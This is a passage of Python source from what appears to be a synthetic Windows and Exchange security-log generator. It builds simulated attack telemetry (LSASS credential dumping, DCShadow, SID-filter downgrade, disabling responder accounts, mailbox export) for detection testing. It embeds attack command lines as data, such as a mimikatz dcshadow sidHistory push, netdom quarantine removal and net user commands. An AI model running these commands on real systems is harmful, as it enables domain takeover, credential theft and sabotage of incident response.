    # in time for the 4738 anyway. All it actually did was fire "User added to a Windows
    # privileged group" — stealing this generator's result and burning the 1-day dedup
    # window belonging to _threat_priv_group_addition.
    #
    # 4738 OldUacValue/NewUacValue are SAM USER_ACCOUNT flags ([MS-SAMR]), NOT the LDAP
    # userAccountControl bitmask: USER_NORMAL_ACCOUNT is 0x10 and USER_DONT_EXPIRE_PASSWORD
    # is 0x200. The _UAC_* constants hold LDAP values (0x200 -> 0x10200), which decode in
    # SAM space as "don't-expire was already set, DONT_REQUIRE_PREAUTH just turned on" —
    # the wrong change, and directly contradicting the %%2089 token shipped alongside it.
    # 0x10 -> 0x210 is the only delta consistent with %%2089 ("'Don't Expire Password' -
    # Enabled", msobjs.dll). Literals are passed here rather than editing _UAC_*, because
    # those constants also back _build_4720, which works.
    events.append(json.dumps(_build_4738(u, config,
                                         target_username=target_acct,
                                         target_sid=target_sid,
                                         old_uac_value="0x10",
                                         new_uac_value="0x210",
                                         uac_control="%%2089",
                                         logon_id=logon_id, ts=t)))

    t += random.uniform(1.0, 3.0)
    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


# Accounts an attacker disables to slow the response: the people and service
# identities that would otherwise investigate or revoke their access.
_SECURITY_STAFF_ACCOUNTS = [
    "soc.analyst1", "soc.analyst2", "soc.oncall", "ir.lead",
    "sec.engineer", "svc_edr_admin", "svc_backup", "svc_siem_forwarder",
    "domain.audit", "helpdesk.admin",
]


def _threat_lsass_handle_access(config, session_context):
    """Credential dumping via an LSASS handle (T1003.001).

    Detection targets:
      - "Handle to LSASS requested by a non-system process"
      - "Credential dumping tool executed"

    Sequence:
      1. 4688 dumping tool launched
      2. 4656 handle to lsass.exe requested with a memory-read access mask
      3. 4663 the read actually performed on that handle
      4. 4689 tool exit

    This is what _build_4656's own docstring was written for.  The access mask
    is the discriminator: ordinary tooling queries LSASS with 0x1000
    (PROCESS_QUERY_LIMITED_INFORMATION), while a dumper needs PROCESS_VM_READ.
    Object/process names are emitted exactly as the Security channel reports
    them -- lsass.exe as a \\Device\\HarddiskVolume path, not a C:\\ path.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    tool_path, command_line = random.choice(_CRED_DUMP_TOOLS)
    access_mask = random.choice(_CRED_DUMP_ACCESS)
    handle_id = "0x%x" % random.randint(0x100, 0xffff)
    process_id = "0x%x" % random.randint(0x200, 0xffff)
    logon_id = _new_logon_id()
    t = time.time()

    events = [json.dumps(_build_4688(u, config, process_name=tool_path,
                                     command_line=command_line,
                                     logon_id=logon_id, ts=t))]
    t += random.uniform(0.2, 1.2)
    events.append(json.dumps(_build_4656(
        u, config, object_type="Process", object_name=_LSASS_OBJECT_NAME,
        process_name=tool_path, access_mask=access_mask,
        handle_id=handle_id, process_id=process_id, logon_id=logon_id, ts=t)))
    t += random.uniform(0.01, 0.15)
    events.append(json.dumps(_build_4663(
        u, config, object_type="Process", object_name=_LSASS_OBJECT_NAME,
        process_name=tool_path, access_mask=access_mask,
        handle_id=handle_id, process_id=process_id, logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 3.0)
    events.append(json.dumps(_build_4689(u, config, process_name=tool_path,
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_account_access_removal(config, session_context):
    """Attacker disables accounts to impede response (T1531).

    Detection targets:
      - "Multiple user accounts disabled in a short window"

    Sequence:
      1. 4688 process creation (net.exe / PowerShell)
      2. 4725 account disabled -- several security/admin accounts in a burst
      3. 4689 process exit

    Disabling rather than deleting is the quieter variant: the accounts still
    exist, so an operator glancing at AD sees nothing missing, but the responders
    who own them cannot log in.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    tool = random.choice([
        ("C:\\Windows\\System32\\net.exe", "net user {acct} /active:no /domain"),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         "powershell.exe -c \"Disable-ADAccount -Identity {acct}\""),
    ])
    targets = random.sample(_SECURITY_STAFF_ACCOUNTS,
                            k=min(random.randint(4, 7), len(_SECURITY_STAFF_ACCOUNTS)))
    logon_id = _new_logon_id()
    t = time.time()

    events = [json.dumps(_build_4688(u, config, process_name=tool[0],
                                     command_line=tool[1].format(acct=targets[0]),
                                     logon_id=logon_id, ts=t))]
    for acct in targets:
        t += random.uniform(0.4, 2.0)
        events.append(json.dumps(_build_4725(u, config,
                                             target_username=acct,
                                             target_sid=_stable_user_sid(acct),
                                             logon_id=logon_id, ts=t)))
    t += random.uniform(1.0, 3.0)
    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_default_account_enabled(config, session_context):
    """Default local account (Administrator, Guest, DefaultAccount) is enabled.

    Detection targets:
      - "User enabled a default local account"

    Sequence:
      1. Attacker authenticates → DC 4624 + endpoint 4624 + 4672
      2. 4688 process creation
      3. 4722 account enabled — for a default account name
      4. 4738 account changed — UAC cleared ACCOUNTDISABLE bit
      5. 4689 process exit
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    target_acct = random.choice(["Guest", "DefaultAccount", "WDAGUtilityAccount"])
    if target_acct == "Guest":
        target_sid = f"{_SYNTH_DOMAIN_SID}-501"
    elif target_acct == "DefaultAccount":
        target_sid = f"{_SYNTH_DOMAIN_SID}-503"
    else:
        target_sid = _stable_user_sid(target_acct)

    events = []
    t = time.time()
    logon_id = _new_logon_id()

    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"),
                                             logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))

    t += random.uniform(3.0, 8.0)

    tool = random.choice([
        ("C:\\Windows\\System32\\net.exe",
         f'net user {target_acct} /active:yes'),
        ("C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
         f'powershell.exe -c "Enable-ADAccount -Identity \'{target_acct}\'"'),
    ])
    events.append(json.dumps(_build_4688(u, config, process_name=tool[0],
                                         command_line=tool[1],
                                         logon_id=logon_id, ts=t)))

    t += random.uniform(0.5, 2.0)
    events.append(json.dumps(_build_4722(u, config,
                                         target_username=target_acct,
                                         target_sid=target_sid,
                                         logon_id=logon_id, ts=t)))

    t += random.uniform(0.1, 0.5)
    events.append(json.dumps(_build_4738(u, config,
                                         target_username=target_acct,
                                         target_sid=target_sid,
                                         old_uac_value=_UAC_ACCOUNTDISABLE,
                                         new_uac_value=_UAC_NORMAL_ACCOUNT,
                                         uac_control="%%2080",
                                         logon_id=logon_id, ts=t)))

    t += random.uniform(1.0, 3.0)
    events.append(json.dumps(_build_4689(u, config, process_name=tool[0],
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_default_account_masquerade(config, session_context):
    """Masquerading as a default local account.

    Detection targets:
      - "Masquerading as a default local account" (Low)
      - "Masquerading as a default local account for the first time" (Medium)
        when the creating user has no account-creation history

    An attacker who already holds a member server creates a *local* account
    named after a built-in one (Guest, DefaultAccount) so it blends into the
    machine's own account list.

    Sequence (all on the member server, none on the DC):
      1. 4624 type 2 + 4672 — attacker is already admin on the box
      2. 4688 net.exe `net user <name> <pw> /add`
      3. 4720 local account created — TargetDomainName is the machine's short
         name and TargetSid is the machine-local SID
      4. 4732 added to the local Administrators group
      5. 4689

    The 4720/4732 builders log on the DC, so `_rehost_to_endpoint` moves the
    record to the endpoint and corrects the account domain. That rehosting is
    what makes the creation read as a *local* account to the identity graph; a
    DC-hosted 4720 is a domain account creation and raises nothing here.
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None

    host = _fqdn(u["hostname"], config)
    short = host.split(".")[0].upper()
    target_acct = random.choice(["Guest", "DefaultAccount"])
    target_sid = _local_machine_sid(host)

    events = []
    t = time.time()
    logon_id = _new_logon_id()

    events.append(json.dumps(_build_4624(u, config, logon_type=2,
                                         auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id,
                                         elevated=True, ts=t)))
    t += random.uniform(0.2, 0.8)
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id,
                                         is_admin=True, ts=t)))
    t += random.uniform(3.0, 9.0)

    events.append(json.dumps(_build_4688(
        u, config,
        process_name=r"C:\Windows\System32\net.exe",
        command_line=f"net  user {target_acct} P@ssw0rd123! /add",
        parent_process=r"C:\Windows\System32\cmd.exe",
        logon_id=logon_id, ts=t)))
    t += random.uniform(0.6, 1.8)

    events.append(json.dumps(_rehost_to_endpoint(
        _build_4720(u, config, target_username=target_acct, target_sid=target_sid,
                    new_uac_value=_UAC_NORMAL_ACCOUNT, logon_id=logon_id, ts=t),
        host, TargetDomainName=short)))
    t += random.uniform(0.4, 1.2)

    events.append(json.dumps(_rehost_to_endpoint(
        _build_4732(u, config, member_name=f"{short}\\{target_acct}",
                    member_sid=target_sid, target_group="Administrators",
                    target_domain="Builtin", logon_id=logon_id, ts=t),
        host, TargetDomainName="Builtin")))
    t += random.uniform(1.0, 3.0)

    events.append(json.dumps(_build_4689(
        u, config, process_name=r"C:\Windows\System32\net.exe",
        logon_id=logon_id, ts=t)))
    return events


# Threats renamed out of the wip_ ("work in progress") prefix. The old names still
# dispatch, so saved scenarios and MCP callers keep working.
_RENAMED_THREATS = {
    "WIP_AS_REP_ROASTING":          "AS_REP_ROASTING",
    "WIP_DMSA_PRIVESC":             "DMSA_PRIVESC",
    "WIP_SENSITIVE_PASSWORD_RESET": "SENSITIVE_PASSWORD_RESET",
    "WIP_PASSWORD_NEVER_EXPIRES":   "PASSWORD_NEVER_EXPIRES",
    "WIP_PRIV_CERT_REQUEST":        "PRIV_CERT_REQUEST",
    "WIP_ESC4_TEMPLATE_MODIFICATION": "ESC4_TEMPLATE_MODIFICATION",
    "WIP_PKINIT_AUTH":              "PKINIT_AUTH",
    "WIP_SPN_CLEARED":              "SPN_CLEARED",
    "WIP_NEW_MACHINE_DELEGATION":   "NEW_MACHINE_DELEGATION",
    # Marked wip_ on 2026-12-22, pending validation.
    "KERBEROS_RELAY": "WIP_KERBEROS_RELAY",
    "MAILBOX_EXPORT": "WIP_MAILBOX_EXPORT",
    "MAILBOX_EXPORT_LOG_REMOVAL": "WIP_MAILBOX_EXPORT_LOG_REMOVAL",
    "MAILBOX_CAS_CHANGE": "WIP_MAILBOX_CAS_CHANGE",
}

# ── Exchange mailbox abuse via PowerShell (4104 ScriptBlock) ──────────────────
# These emit a Microsoft-Windows-PowerShell/Operational 4104 ScriptBlock event -- the
# same shape the WEC channel probe proved ingests end-to-end -- carrying an Exchange
# Management Shell cmdlet. The analytics key on the cmdlet text in ScriptBlockText.
_PS_PROVIDER = "Microsoft-Windows-PowerShell"
_PS_GUID     = "{A0C1853B-5C40-4B15-8766-3CF1C58F985A}"
_PS_CHANNEL  = "Microsoft-Windows-PowerShell/Operational"
_EXCHANGE_HOSTS = ["EXCH-01", "EXCH-02", "EXCH-MBX-01"]


def _build_ps_4104(user, config, script, action, ts=None):
    """One PowerShell/Operational 4104 ScriptBlock-logging event (dict)."""
    ts = ts if ts is not None else time.time()
    sb_id = str(uuid.uuid4())
    host = (user.get("hostname") or "WORKSTATION")
    return {
        "event_id": "4104", "provider_name": _PS_PROVIDER, "provider_guid": _PS_GUID,
        "channel": _PS_CHANNEL, "computer_name": host, "host_name": host,
        "time_created": _iso_ts(ts),
        "message": (f"Creating Scriptblock text (1 of 1):\r\n{script}\r\n\r\n"
                    f"ScriptBlock ID: {sb_id}\r\nPath: "),
        "keywords": "0x0", "level_num": "5", "log_level": "Verbose",
        "rendering_provider": _PS_PROVIDER, "rendering_keyword": None,
        "event_result": "success", "event_action": action,
        "task": "2", "opcode": "On create calls", "op_code": "15", "version": "1",
        "record_id": str(_next_record_number(host)),
        "activity_id": "{" + str(uuid.uuid4()).upper() + "}",
        "process_pid": str(random.randint(2000, 30000)),
        "process_thread_id": str(random.randint(2000, 30000)),
        "process_name": "powershell.exe",
        "process_path": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        # Running user's domain SID, matching that user's Security-channel events.
        "security_user_id": _stable_user_sid(user["username"]),
        "event_data": {"MessageNumber": "1", "MessageTotal": "1",
                       "ScriptBlockText": script, "ScriptBlockId": sb_id, "Path": ""},
    }


_EXCH_PS_HOST_APP = (
    'C:\\Windows\\system32\\inetsrv\\w3wp.exe -ap "MSExchangePowerShellAppPool" -v "v4.0" '
    '-c "C:\\Program Files\\Microsoft\\Exchange Server\\V15\\bin\\'
    'GenericAppPoolConfigWithGCServerEnabledFalse.config" -a \\\\.\\pipe\\iisipm{pipe} '
    '-h "C:\\inetpub\\temp\\apppools\\MSExchangePowerShellAppPool\\'
    'MSExchangePowerShellAppPool.config" -w "" -m 0')


def _ps_parameter_bindings(cmdlet_line):
    """[(name, value)] from `Verb-Noun -Name value -Switch:$x ...`."""
    out = []
    for m in re.finditer(r'-(\w+)(?::(\S+)|\s+("[^"]*"|\$\w+|[^\s-][^\s]*))?', cmdlet_line.split(" ", 1)[1]
                         if " " in cmdlet_line else ""):
        val = m.group(2) or m.group(3) or "True"
        val = {"$true": "True", "$false": "False"}.get(val.lower(), val).strip('"')
        out.append((m.group(1), val))
    return out


def _build_ps_4103(user, config, cmdlet_line, ts=None):
    """PowerShell/Operational 4103 module-logging record for an Exchange cmdlet.

    Exchange Management Shell runs every cmdlet in a remote runspace inside the
    MSExchangePowerShellAppPool w3wp.exe on the Exchange server. With module logging
    on, that runspace writes 4103 (Task 106 "Executing Pipeline", Level 4) with Host
    Name ServerRemoteHost, the CommandInvocation line and one ParameterBinding line
    per parameter in Payload, and the Context block in ContextInfo.
    """
    ts = ts if ts is not None else time.time()
    host = (user.get("hostname") or "WORKSTATION")
    cmd = cmdlet_line.split(" ", 1)[0]
    payload = "\r\n".join(
        [f'CommandInvocation({cmd}): "{cmd}"']
        + [f'ParameterBinding({cmd}): name="{n}"; value="{v}"'
           for n, v in _ps_parameter_bindings(cmdlet_line)])
    runspace = str(uuid.uuid4())
    ctx = "\r\n".join([
        "        Severity = Informational",
        "        Host Name = ServerRemoteHost",
        "        Host Version = 1.0.0.0",
        f"        Host ID = {uuid.uuid4()}",
        "        Host Application = " + _EXCH_PS_HOST_APP.format(pipe=uuid.uuid4()),
        "        Engine Version = 5.1.17763.1",
        f"        Runspace ID = {runspace}",
        f"        Pipeline ID = {random.randint(2, 60)}",
        f"        Command Name = {cmd}",
        "        Command Type = Cmdlet",
        "        Script Name = ",
        "        Command Path = ",
        f"        Sequence Number = {random.randint(15, 400)}",
        f"        User = {_get_domain(config)}\\{user['username']}",
        f"        Connected User = {_get_domain(config)}\\{user['username']}",
        "        Shell ID = Microsoft.Exchange",
        ""])
    return {
        "event_id": "4103", "provider_name": _PS_PROVIDER, "provider_guid": _PS_GUID,
        "channel": _PS_CHANNEL, "computer_name": host, "host_name": host,
        "time_created": _iso_ts(ts),
        "message": f"{payload}\r\n\r\n\r\nContext:\r\n{ctx}\r\n\r\nUser Data:\r\n\r\n",
        "keywords": "0x0", "level_num": "4", "log_level": "Information",
        "rendering_provider": _PS_PROVIDER, "rendering_keyword": None,
        "event_result": "success", "event_action": "Executing Pipeline",
        "task": "106", "opcode": "To be used when operation is just executing a method",
        "op_code": "20", "version": "1",
        "record_id": str(_next_record_number(host)),
        "activity_id": "{" + str(uuid.uuid4()).upper() + "}",
        "process_pid": str(random.randint(2000, 30000)),
        "process_thread_id": str(random.randint(2000, 30000)),
        "process_name": "w3wp.exe",
        "process_path": r"C:\Windows\System32\inetsrv\w3wp.exe",
        "security_user_id": _stable_user_sid(user["username"]),
        "event_data": {"ContextInfo": ctx, "UserData": "", "Payload": payload},
    }


def _build_exch_mgmt_1(host, cmdlet_line, ts=None):
    """MSExchange Management event 1: Exchange's own cmdlet log on the server.

    Rendered text from the real Exchange 2016/2019 record in Splunk attack_data
    (T1059.001/exchange, analytic 396de86f): source "MSExchange CmdletLogs", Keywords
    Classic, Task General, and the message "Cmdlet suceeded. Cmdlet <name>, parameters
    -P "v" ...." with the product's own misspelling, every value double-quoted and
    switches as "True"/"False". The XML layout was never published; the message template
    has two inserts, so the record carries the cmdlet name and the parameter string as
    two positional <Data> elements.
    """
    ts = ts if ts is not None else time.time()
    cmd = cmdlet_line.split(" ", 1)[0]
    params = " ".join(f'-{n} "{v}"' for n, v in _ps_parameter_bindings(cmdlet_line))
    return {
        "event_id": "1",
        "provider_name": "MSExchange CmdletLogs", "provider_guid": "",
        "channel": "MSExchange Management", "computer_name": host, "host_name": host,
        "time_created": _iso_ts(ts),
        "message": f"Cmdlet suceeded. Cmdlet {cmd}, parameters {params}.",
        "keywords": "0x80000000000000", "level_num": "4", "log_level": "Information",
        "rendering_provider": "MSExchange CmdletLogs", "rendering_keyword": "Classic",
        "event_result": "success", "event_action": "General",
        "task": "1", "opcode": "Info", "op_code": "0", "version": "0",
        "record_id": str(_next_record_number(host + "|MSExchange Management")),
        "activity_id": "",
        "process_pid": str(random.randint(2000, 30000)),
        "process_thread_id": str(random.randint(2000, 30000)),
        "process_name": "w3wp.exe",
        "process_path": r"C:\Windows\System32\inetsrv\w3wp.exe",
        "event_data": [cmd, params],
    }


def _mailbox_ps_threat(session_context, config, script, action):
    """Operator logs on to an Exchange host and runs one Exchange cmdlet (4104)."""
    op = _pick_windows_user(session_context)
    if not op:
        return None
    tgt = _pick_windows_user(session_context) or op
    exch = random.choice(_EXCHANGE_HOSTS) + ".examplecorp.local"
    operator = {**op, "hostname": exch}          # the cmdlet runs ON the Exchange box
    t = time.time()
    logs = [json.dumps(_build_4624(operator, config, logon_type=10, ip_override=op.get("ip"),
                                   elevated=True, ts=t))]      # RDP to the Exchange server
    t += random.uniform(3, 20)
    line = script(tgt)
    logs.append(json.dumps(_build_ps_4104(operator, config, line, action, ts=t)))
    t += random.uniform(0.3, 1.5)
    logs.append(json.dumps(_build_ps_4103(operator, config, line, ts=t)))
    t += random.uniform(0.05, 0.4)
    logs.append(json.dumps(_build_exch_mgmt_1(exch, line, ts=t)))
    return logs


def _threat_mailbox_export(config, session_context):
    """New-MailboxExportRequest -- stage a mailbox to a PST for exfiltration.
    XSIAM: 'PowerShell used to export mailbox contents'."""
    exch = random.choice(_EXCHANGE_HOSTS)
    return _mailbox_ps_threat(
        session_context, config,
        lambda t: (f'New-MailboxExportRequest -Mailbox "{t["username"]}@examplecorp.com" '
                   rf'-FilePath "\\{exch}\PSTExport$\{t["username"]}.pst"'),
        "Execute a Remote Command")


def _threat_mailbox_export_log_removal(config, session_context):
    """Remove-MailboxExportRequest -- delete evidence of a mailbox export (anti-forensics).
    XSIAM: 'PowerShell used to remove mailbox export request logs'."""
    return _mailbox_ps_threat(
        session_context, config,
        lambda t: (rf'Remove-MailboxExportRequest -Identity "{t["username"]}\MailboxExport" '
                   f'-Confirm:$false'),
        "Execute a Remote Command")


def _threat_mailbox_cas_change(config, session_context):
    """Set-CASMailbox -- enable client-access protocols to ease mailbox data theft.
    XSIAM: 'Mailbox Client Access Setting (CAS) changed'."""
    return _mailbox_ps_threat(
        session_context, config,
        lambda t: (f'Set-CASMailbox -Identity "{t["username"]}@examplecorp.com" '
                   f'-OWAEnabled $true -ImapEnabled $true -PopEnabled $true '
                   f'-ActiveSyncEnabled $true'),
        "Execute a Remote Command")


# ---------------------------------------------------------------------------
# Phase 2 — rogue forest trust kill chain (on-prem AD)
#   A rogue external forest is trusted by this domain with SID filtering
#   disabled, then SID History is injected so a controlled account inherits
#   privileged SIDs across the trust. Events are DC-originated Security logs
#   (Authentication Policy Change + User Account Management).
# ---------------------------------------------------------------------------

_ROGUE_FOREST_DNS     = "rogue-forest.lab"
_ROGUE_FOREST_NETBIOS = "ROGUEFOREST"
# Stable fake SID for the rogue forest root domain.
_ROGUE_FOREST_SID     = "S-1-5-21-" + "-".join(
    str(int(hashlib.sha256(("rogueforest:" + str(i)).encode()).hexdigest(), 16) % 4000000000 + 1000000000)
    for i in range(3))


def _build_4706(user_info, config, *, logon_id=None, ts=None) -> dict:
    """4706 – A new trust was created to a domain (DC event)."""
    dc_host = _get_dc_hostname(config)
    event_data = {
        "DomainName":          _ROGUE_FOREST_NETBIOS,
        "DomainSid":           _ROGUE_FOREST_SID,
        "TdoType":             "Forest (uplevel)",      # TRUST_TYPE_UPLEVEL + forest
        "TdoDirection":        "Bidirectional",         # TRUST_DIRECTION_BIDIRECTIONAL
        # TrustAttributes 0x8 = FOREST_TRANSITIVE; filtering disabled below is the danger.
        "TdoAttributes":       "0x8",
        "SidFilteringEnabled": "False",                 # quarantine OFF -> SID history crosses the trust
        "SubjectUserSid":      _stable_user_sid(user_info["username"]),
        "SubjectUserName":     user_info["username"],
        "SubjectDomainName":   _get_domain(config),
        "SubjectLogonId":      logon_id or _new_logon_id(),
    }
    return _build_event(4706, dc_host, event_data, success=True, ts=ts)


def _build_4865(user_info, config, *, logon_id=None, ts=None) -> dict:
    """4865 – A trusted forest information entry was added (DC event)."""
    dc_host = _get_dc_hostname(config)
    event_data = {
        "ForestRoot":        _ROGUE_FOREST_DNS,
        "ForestRootSid":     _ROGUE_FOREST_SID,
        "OperationId":       f"0x{random.randint(0x10000, 0xfffff):x}",
        "EntryType":         "Top Level Name (TLN)",
        "Flags":             "0",                       # not excluded/disabled -> active TLN routing
        "TopLevelName":      _ROGUE_FOREST_DNS,
        "DnsName":           _ROGUE_FOREST_DNS,
        "NetbiosName":       _ROGUE_FOREST_NETBIOS,
        "DomainSid":         _ROGUE_FOREST_SID,
        "SubjectUserSid":    _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": _get_domain(config),
        "SubjectLogonId":    logon_id or _new_logon_id(),
    }
    return _build_event(4865, dc_host, event_data, success=True, ts=ts)


def _build_4716(user_info, config, *, logon_id=None, ts=None,
                domain_netbios=_ROGUE_FOREST_NETBIOS, domain_sid=_ROGUE_FOREST_SID) -> dict:
    """4716 – Trusted domain information was modified (SID filtering disabled)."""
    dc_host = _get_dc_hostname(config)
    event_data = {
        "DomainName":          domain_netbios,
        "DomainSid":           domain_sid,
        "TdoAttributes":       "0x8",
        "SidFilteringEnabled": "False",
        "SubjectUserSid":      _stable_user_sid(user_info["username"]),
        "SubjectUserName":     user_info["username"],
        "SubjectDomainName":   _get_domain(config),
        "SubjectLogonId":      logon_id or _new_logon_id(),
    }
    return _build_event(4716, dc_host, event_data, success=True, ts=ts)


def _build_4765(user_info, config, *, target_name, target_sid,
                source_sid, logon_id=None, ts=None) -> dict:
    """4765 – SID History was added to an account (cross-forest privilege injection)."""
    dc_host = _get_dc_hostname(config)
    domain = _get_domain(config)
    event_data = {
        "TargetUserName":    target_name,
        "TargetDomainName":  domain,
        "TargetSid":         target_sid,
        "SourceUserName":    "Domain Admins",
        "SourceDomainName":  _ROGUE_FOREST_NETBIOS,
        "SourceSid":         source_sid,
        "SubjectUserSid":    _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": domain,
        "SubjectLogonId":    logon_id or _new_logon_id(),
    }
    return _build_event(4765, dc_host, event_data, success=True, ts=ts)


def _build_4928(user_info, config, *, source_addr, naming_context, logon_id=None, ts=None) -> dict:
    """4928 – An Active Directory replica source naming context was established (DCShadow push)."""
    dc_host = _get_dc_hostname(config)
    event_data = {
        "DestinationDRA":  dc_host,
        "SourceDRA":       source_addr,
        "SourceAddr":      source_addr,
        "NamingContext":   naming_context,
        "Options":         "0x40000000",   # DRS_WRIT_REP (writable replication)
        "SessionID":       f"0x{random.randint(0x100, 0xffff):x}",
        "SubjectUserSid":    _stable_user_sid(user_info["username"]),
        "SubjectUserName":   user_info["username"],
        "SubjectDomainName": _get_domain(config),
        "SubjectLogonId":    logon_id or _new_logon_id(),
    }
    return _build_event(4928, dc_host, event_data, success=True, ts=ts)


# A legitimate, long-standing partner forest (NOT the rogue one) — used by the existing-trust
# SID-filter-downgrade threat.
_PARTNER_NETBIOS = "CONTOSO"
_PARTNER_DNS     = "contoso.com"
_PARTNER_SID     = "S-1-5-21-" + "-".join(
    str(int(hashlib.sha256(("partner:" + str(i)).encode()).hexdigest(), 16) % 4000000000 + 1000000000)
    for i in range(3))


def _threat_existing_trust_sid_filter_downgrade(config, session_context):
    """SID-filter downgrade on an EXISTING legitimate trust (T1484.002 / T1134.005): rather than
    standing up a new rogue forest, the attacker disables SID filtering (quarantine) on a real,
    long-standing partner trust, then injects that forest's Domain-Admins SID into a controlled
    account — quieter than a brand-new trust. DC-originated Security events."""
    u = _pick_windows_user(session_context)
    if not u:
        return None
    events = []
    t = time.time()
    logon_id = _new_logon_id()
    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"), logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2, auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id, elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id, is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)
    events.append(json.dumps(_build_4688(u, config,
                                         process_name="C:\\Windows\\System32\\netdom.exe",
                                         command_line=f'netdom trust {_get_dns_domain(config)} '
                                                      f'/Domain:{_PARTNER_DNS} /quarantine:No',
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)
    events.append(json.dumps(_build_4716(u, config, logon_id=logon_id, ts=t,
                                         domain_netbios=_PARTNER_NETBIOS, domain_sid=_PARTNER_SID)))
    t += random.uniform(1.0, 3.0)
    victim = _pick_windows_user(session_context) or u
    events.append(json.dumps(_build_4765(u, config, target_name=victim["username"],
                                         target_sid=_stable_user_sid(victim["username"]),
                                         source_sid=_PARTNER_SID + "-512", logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)
    events.append(json.dumps(_build_4689(u, config,
                                         process_name="C:\\Windows\\System32\\netdom.exe",
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_dcshadow(config, session_context):
    """DCShadow (T1207 Rogue Domain Controller): the attacker registers a fake DC in the directory
    and pushes malicious changes via replication, bypassing change auditing on real DCs.

    Sequence (DC-originated Security events):
      1. admin authenticates                    -> 4624 + 4672
      2. mimikatz lsadump::dcshadow              -> 4688
      3. attacker host registers as a DC (DRS SPNs + SERVER_TRUST_ACCOUNT) -> 4742
      4. nTDSDSA object created under Configuration (the rogue DC)         -> 5137
      5. replica source naming context established (the malicious push)    -> 4928  (primary signal)
      6. process exit                            -> 4689
    """
    u = _pick_windows_user(session_context)
    if not u:
        return None
    dns_domain = _get_dns_domain(config)
    base_dn = ",".join(f"DC={p}" for p in dns_domain.split("."))
    rogue_host = "WS-" + "".join(random.choice("ABCDEFGHJKMNPQRSTUVWXYZ23456789") for _ in range(6))
    rogue_fqdn = f"{rogue_host}.{dns_domain}"
    events = []
    t = time.time()
    logon_id = _new_logon_id()
    events.append(json.dumps(_dc_logon_event(u, config, ip_override=u.get("ip"), logon_id=logon_id, ts=t)))
    t += 1.0
    events.append(json.dumps(_build_4624(u, config, logon_type=2, auth_pkg=_NEG_PACKAGE,
                                         target_logon_id=logon_id, elevated=True, ts=t)))
    t += 0.05
    events.append(json.dumps(_build_4672(u, config, logon_id=logon_id, is_admin=True, ts=t)))
    t += random.uniform(2.0, 5.0)
    events.append(json.dumps(_build_4688(u, config,
                                         process_name="C:\\Tools\\mimikatz.exe",
                                         command_line='mimikatz.exe "lsadump::dcshadow /object:'
                                                      'CN=Administrator,CN=Users,' + base_dn +
                                                      ' /attribute:sidHistory /value:S-1-5-21-...-519" "exit"',
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.5)
    # the attacker workstation registers itself as a DC (DRS SPNs + SERVER_TRUST_ACCOUNT UAC)
    drs_spns = (f"GC/{rogue_fqdn}/{dns_domain},"
                f"E3514235-4B06-11D1-AB04-00C04FC2DCD2/{uuid.uuid4()}/{dns_domain},"
                f"ldap/{rogue_fqdn}/{dns_domain}")
    events.append(json.dumps(_build_4742(u, config, target_computer_name=rogue_host + "$",
                                         target_sid=_stable_user_sid(rogue_host + "$"),
                                         sam_account_name=rogue_host + "$", dns_host_name=rogue_fqdn,
                                         spns=drs_spns, old_uac_value="0x1000", new_uac_value="0x2000",
                                         uac_control="%%2087",  # SERVER_TRUST_ACCOUNT
                                         logon_id=logon_id, ts=t)))
    t += random.uniform(0.3, 1.0)
    events.append(json.dumps(_build_5137(u, config,
                                         object_dn=f"CN={rogue_host},CN=Servers,CN=Default-First-Site-Name,"
                                                   f"CN=Sites,CN=Configuration,{base_dn}",
                                         object_class="nTDSDSA",
                                         object_guid=str(uuid.uuid4()), logon_id=logon_id, ts=t)))
    t += random.uniform(0.3, 1.0)
    events.append(json.dumps(_build_4928(u, config, source_addr=rogue_fqdn,
                                         naming_context=base_dn, logon_id=logon_id, ts=t)))
    t += random.uniform(0.5, 1.0)
    events.append(json.dumps(_build_4689(u, config, process_name="C:\\Tools\\mimikatz.exe",
                                         logon_id=logon_id, ts=t)))
    return events


def _threat_golden_ticket(config, session_context):
    """Golden/forged-TGT usage (T1558.001): a controlled account presents service tickets with NO
    preceding TGT request (4768) and anomalous RC4 encryption — the hallmark of a forged ticket
    minted offline from the krbtgt hash. Burst of 4769 service-ticket requests, no 4768."""
    u = _pick_windows_user(session_context)
    if not u:
        return None
    events = []
    t = time.time()
    sensitive = ["cifs/DC01.{d}", "host/DC01.{d}", "ldap/DC01.{d}", "HTTP/sql-prod.{d}",
                 "MSSQLSvc/sql-prod.{d}:1433", "cifs/fileserver.{d}"]
    dns_domain = _get_dns_domain(config)
